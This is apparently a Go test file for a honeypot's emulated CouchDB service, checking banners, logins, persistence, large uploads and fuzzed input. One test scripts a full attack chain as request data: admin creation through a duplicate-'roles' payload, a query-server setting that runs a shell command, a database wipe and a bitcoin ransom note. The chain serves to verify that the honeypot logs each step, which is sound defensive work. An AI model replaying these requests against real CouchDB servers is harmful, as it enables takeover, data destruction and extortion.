package couchdb

import (
	"encoding/base64"
	"fmt"
	"strings"
	"testing"
	"time"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/services/net/wire"
	"github.com/the-it-dept/honeypot/internal/services/net/wire/wiretest"
	"github.com/the-it-dept/honeypot/internal/testkit"
)

func req(line, body string) string {
	return fmt.Sprintf("%s HTTP/1.1\r\nHost: x\r\nConnection: close\r\nAuthorization: Basic YWRtaW46YWRtaW4=\r\nContent-Length: %d\r\n\r\n%s", line, len(body), body)
}

func TestWelcome(t *testing.T) {
	s := wiretest.Make(t, New)
	c := wiretest.Dial(t, s, "couchdb")
	c.Send("GET / HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
	got := c.All()
	if !strings.HasPrefix(got, "HTTP/1.1 200 OK\r\nCache-Control: must-revalidate\r\nConnection: close\r\nContent-Length: ") || !strings.Contains(got, `{"couchdb":"Welcome","version":"3.5.1","git_sha":"44f6a43d8","uuid":"`) || strings.Contains(got, "Content-Length: \r\n") {
		t.Errorf("%q", got)
	}
	c.End()
	c = wiretest.Dial(t, s, "couchdb")
	c.Send("GET / HTTP/1.0\r\n\r\n") // nmap's question
	if got := c.All(); !strings.HasPrefix(got, "HTTP/1.0 200 OK\r\nCache-Control: must-revalidate\r\nConnection: close\r\n") {
		t.Errorf("%q", got)
	}
	c.End()
	c = wiretest.Dial(t, s, "couchdb")
	c.Send("GET /_all_dbs HTTP/1.1\r\nHost: x\r\nConnection: close\r\n\r\n")
	if got := c.All(); !strings.HasSuffix(got, "\r\n\r\n{\"error\":\"unauthorized\",\"reason\":\"You are not a server admin.\"}\n") {
		t.Errorf("%q", got)
	}
	c.End()
}

// The usual attack: make an administrator, set a query server, run it through a view, wipe a database, leave a note.
func TestAttack(t *testing.T) {
	s := wiretest.Make(t, New)
	var all []event.Event
	for _, q := range []struct{ line, body, want string }{
		{"PUT /_users/org.couchdb.user:evil", `{"type":"user","name":"evil","roles":["_admin"],"roles":[],"password":"evil1"}`, "HTTP/1.1 201 Created"},
		{"GET /_all_dbs", "", `["_replicator","_users","deployments","experiments"]`},
		{"GET /deployments/gateway", "", "postgresql://gateway:"},
		{"PUT /_node/_local/_config/query_servers/cmd", `"id > /tmp/pwned"`, "\r\n\r\n\"\"\n"},
		{"PUT /tmpdb", "", `{"ok":true}`},
		{"PUT /tmpdb/_design/x", `{"language":"cmd","views":{"a":{"map":""}}}`, `"id":"_design/x"`},
		{"GET /tmpdb/_design/x/_view/a", "", "os_process_error"},
		{"DELETE /experiments", "", `{"ok":true}`},
		{"PUT /experiments/x", "{}", "Database does not exist."},
		{"POST /tmpdb", `{"note":"Your data is backed up. Send 0.01 BTC to restore it"}`, `"ok":true`},
		{"GET /tmpdb/_all_docs?include_docs=true", "", `"total_rows":2`},
	} {
		c := wiretest.Dial(t, s, "couchdb")
		c.Send(req(q.line, q.body))
		if got := c.All(); !strings.Contains(got, q.want) {
			t.Errorf("%s: %q", q.line, got)
		}
		all = append(all, c.End()...)
	}
	wiretest.Login(t, all, "admin", "admin")
	wiretest.Find(t, all, "account.created", nil)
	wiretest.Find(t, all, "ransom.note", nil)
	wiretest.Find(t, all, event.Command, func(e event.Event) bool { return strings.HasPrefix(e.Command, "id > /tmp/pwned") })
	wiretest.Find(t, all, event.FileUpload, func(e event.Event) bool { return e.File == "/tmp/pwned" })
}

const admin = "Authorization: Basic YWRtaW46YWRtaW4="

func ask(t *testing.T, s any, line, auth, body string) string {
	t.Helper()
	c := wiretest.Dial(t, s, "couchdb")
	defer c.End()
	c.Send(fmt.Sprintf("%s HTTP/1.1\r\nHost: x\r\n%s\r\nConnection: close\r\nContent-Length: %d\r\n\r\n%s", line, auth, len(body), body))
	return c.All()
}

// One password is right for a user, a made one works, a forged cookie does not, and all that is there after a restart.
func TestStays(t *testing.T) {
	d, _, stop := testkit.Deps()
	defer stop()
	basic := func(up string) string { return "Authorization: Basic " + base64.StdEncoding.EncodeToString([]byte(up)) }
	cookie := ""
	s := wiretest.Restart(t, New, d, func(s any) {
		for _, q := range [][4]string{
			{"GET /_all_dbs", basic("admin:one"), "", "200 OK"},
			{"GET /_all_dbs", basic("admin:two"), "", `{"error":"unauthorized","reason":"Name or password is incorrect."}`},
			{"PUT /_users/org.couchdb.user:evil", "X-A: b", `{"type":"user","name":"evil","roles":["_admin"],"password":"evil1"}`, "201 Created"},
			{"PUT /_node/_local/_config/admins/root2", basic("admin:one"), `"pw2"`, "200 OK"},
			{"PUT /mine", basic("evil:evil1"), "", `{"ok":true}`},
			{"POST /mine/_bulk_docs", basic("root2:pw2"), `{"docs":[{"a":"no id"},{"_id":"b","v":"` + strings.Repeat("Q", 70_000) + `"}]}`, `"id":"b"`},
			{"GET /_session", "Cookie: AuthSession=" + base64.RawURLEncoding.EncodeToString([]byte("admin:FFFFFFFF:x")), "", `"name":null`},
		} {
			if got := ask(t, s, q[0], q[1], q[2]); !strings.Contains(got, q[3]) {
				t.Errorf("%s %s: %.300q", q[0], q[1], got)
			}
		}
		got := ask(t, s, "POST /_session", "Content-Type: application/json", `{"name":"evil","password":"evil1"}`)
		_, cookie, _ = strings.Cut(got, "Set-Cookie: ")
		cookie, _, _ = strings.Cut(cookie, ";")
	})
	if got := ask(t, s, "GET /mine/_all_docs", "Cookie: "+cookie, ""); !strings.Contains(got, `"total_rows":2`) {
		t.Errorf("after a restart, with the cookie %q: %q", cookie, got)
	}
	if got := ask(t, s, "GET /_node/_local/_config/admins", basic("root2:pw2"), ""); !strings.Contains(got, `"root2":"-pbkdf2-`) {
		t.Errorf("administrators %q", got)
	}
}

// A kit that is put in a document is there again, and one that is too large is on record.
func TestBig(t *testing.T) {
	s := wiretest.Make(t, New)
	kit := strings.Repeat("QUJD", 1_000_000)
	if got := ask(t, s, "PUT /experiments/kit", admin, `{"b":"`+kit+`"}`); !strings.Contains(got, " 201 ") {
		t.Errorf("4 MB: %.300q", got)
	}
	if got := ask(t, s, "GET /experiments/kit", admin, ""); !strings.Contains(got, kit) {
		t.Errorf("read back %d bytes", len(got))
	}
	c := wiretest.Dial(t, s, "couchdb")
	c.Send(req("PUT /experiments/kit2", `{"b":"`+kit+kit+kit+`"}`))
	if got := c.All(); !strings.Contains(got, `{"error":"document_too_large","reason":"kit2"}`) {
		t.Errorf("12 MB: %.300q", got)
	}
	wiretest.Find(t, c.End(), "http.request", func(e event.Event) bool { return e.Size > 12_000_000 && e.SHA256 != "" })
}

// TestWhoeverStopsReading has a client that asks for a large document and does not read it: the next one is served.
func TestWhoeverStopsReading(t *testing.T) {
	s := wiretest.Make(t, New)
	ask(t, s, "PUT /experiments/kit", admin, `{"b":"`+strings.Repeat("QUJD", 1_000_000)+`"}`)
	c := wiretest.Dial(t, s, "couchdb")
	c.Send(req("GET /experiments/kit", ""))
	c.Read(10)
	done := make(chan string, 1)
	go func() { done <- ask(t, s, "GET /experiments", admin, "") }()
	select {
	case got := <-done:
		if !strings.Contains(got, " 200 ") {
			t.Errorf("%.200q", got)
		}
	case <-time.After(5 * time.Second):
		t.Error("it waits for the one that does not read")
	}
	_ = c.Close()
	c.End()
}

func FuzzLoad(f *testing.F) {
	f.Add([]byte(`{"DBs":{"a":{"b":{"Rev":"1-x","Body":{"c":[1]}}}},"Config":{"query_servers":{"x":"y"}},"Users":[{"Name":"YQ=="}]}`))
	f.Fuzz(func(t *testing.T, b []byte) {
		s := &store{q: &wire.Quota{}, users: wire.NewAccounts(nil, &wire.Quota{})}
		s.Load(b)
		s.Load(s.Save())
	})
}

func TestJunk(t *testing.T) {
	wiretest.Junk(t, wiretest.Make(t, New), req("PUT /a/b", strings.Repeat("[", 100000)), req("POST /_bulk_docs", "{}"), req("PUT /_node/_local/_config/a/b", "1"), req("GET //%ff/../..", ""), req("POST /experiments/_bulk_docs", `{"docs":[1,null,{"_id":3}]}`), req("PUT /_users/x", `{"name":{}}`))
}

func FuzzServe(f *testing.F) {
	f.Add("PUT /experiments/x?rev=1", `{"a":[1,{"b":null}]}`)
	f.Add("POST /experiments/_bulk_docs", `{"docs":[{"_id":"q"}]}`)
	f.Add("GET /experiments/_find", `{"selector":{}}`)
	f.Add("POST /_replicate", `{"source":"http://192.0.2.1/x","target":{"url":"x"}}`)
	d, _, stop := testkit.Deps()
	f.Cleanup(stop)
	s, _ := New(d)
	f.Fuzz(func(t *testing.T, line, body string) { wiretest.Script(t, s, []byte(req(line, body))) })
}
